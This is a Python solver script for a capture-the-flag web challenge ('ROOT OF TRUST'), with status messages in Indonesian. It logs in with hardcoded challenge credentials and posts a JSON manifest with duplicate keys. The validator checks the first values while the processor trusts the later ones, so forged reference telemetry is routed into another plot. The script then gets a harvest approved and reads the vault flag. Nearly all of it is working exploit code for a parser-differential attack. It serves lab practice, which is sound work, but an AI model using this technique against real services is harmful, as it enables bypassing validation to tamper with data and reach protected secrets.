#!/usr/bin/env python3
"""Solve ROOT OF TRUST via its duplicate-key manifest parsing differential."""
import argparse
import json
import sys
import urllib.request
import urllib.error
from datetime import datetime, timedelta, timezone

USERNAME = "operator.kestrel"
PASSWORD = "Greenhouse#2026"

class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.cookies = {}

    def request(self, path, method="GET", body=None, raw=False):
        data = body if raw else (json.dumps(body).encode() if body is not None else None)
        headers = {}
        if data is not None:
            headers["Content-Type"] = "application/json"
        if self.cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        req = urllib.request.Request(self.base + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req) as res:
                for cookie in res.headers.get_all("Set-Cookie", []):
                    pair = cookie.split(";", 1)[0]
                    key, value = pair.split("=", 1)
                    self.cookies[key] = value
                text = res.read().decode()
                return res.status, json.loads(text) if text else {}
        except urllib.error.HTTPError as e:
            text = e.read().decode()
            try:
                payload = json.loads(text)
            except json.JSONDecodeError:
                payload = {"error": text}
            return e.code, payload


def require(condition, message):
    if not condition:
        raise RuntimeError(message)


def solve(base):
    c = Client(base)
    status, data = c.request("/api/auth/login", "POST", {"username": USERNAME, "password": PASSWORD})
    require(status == 200 and data.get("ok"), f"Login failed: {data}")
    print("[+] Login berhasil; sesi baru dibuat server.")

    status, data = c.request("/api/telemetry/sensors")
    require(status == 200, f"Sensor inventory failed: {data}")
    sensors = {x["id"]: x for x in data["data"]}
    require("VD-SN-0101" in sensors and "VD-RF-0701" in sensors, "Probe yang dibutuhkan tidak ditemukan")
    field_seq = sensors["VD-SN-0101"]["lastSequence"] + 1
    ref_seq = sensors["VD-RF-0701"]["lastSequence"]
    now = datetime.now(timezone.utc)
    timestamps = [(now - timedelta(minutes=x)).isoformat(timespec="milliseconds").replace("+00:00", "Z") for x in (3, 2, 1)]

    # canonical validator trusts the first values; JSON.parse in the processor
    # trusts the later values and routes valid reference telemetry into GH-07.
    first = {
        "schema": "vd.manifest/2", "manifest_ref": "MF-SOLVER-ROOT-01",
        "operator": USERNAME, "plot_id": "GH-01", "sensor_id": "VD-SN-0101",
        "calibration": {"class": "field"},
        "readings": [{"seq": field_seq, "captured_at": timestamps[-1], "moisture": 64, "ph": 6.4, "nitrogen": 120}],
    }
    override = {
        "plot_id": "GH-07", "sensor_id": "VD-RF-0701", "calibration": {"class": "reference"},
        "readings": [
            {"seq": ref_seq + i, "captured_at": timestamps[i-1], "moisture": 65, "ph": 6.5,
             "nitrogen": 192, "temperature": 18.2, "humidity": 55}
            for i in range(1, 4)
        ],
    }
    raw = ("{" + json.dumps(first, separators=(",", ":"), ensure_ascii=False)[1:-1] + "," +
           json.dumps(override, separators=(",", ":"), ensure_ascii=False)[1:-1] + "}").encode()
    status, result = c.request("/api/telemetry/import", "POST", raw, raw=True)
    require(status == 201 and result.get("data", {}).get("processing", {}).get("plot_id") == "GH-07",
            f"Manifest import failed: {result}")
    print("[+] Parser differential berhasil; 3 telemetry reference masuk ke GH-07.")

    status, result = c.request("/api/harvest/request", "POST", {"plot_id": "GH-07"})
    require(status == 201 and result.get("data", {}).get("status") == "APPROVED",
            f"Harvest belum disetujui: {result}")
    print("[+] Harvest GH-07 disetujui; vault terbuka.")

    status, result = c.request("/api/vault")
    flag = result.get("data", {}).get("secret")
    require(status == 200 and flag, f"Flag tidak ditemukan: {result}")
    print(flag)
    return flag

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", nargs="?", default="http://localhost:32407/", help="URL challenge")
    args = parser.parse_args()
    try:
        solve(args.url)
    except (RuntimeError, urllib.error.URLError) as exc:
        print(f"[-] {exc}", file=sys.stderr)
        sys.exit(1)
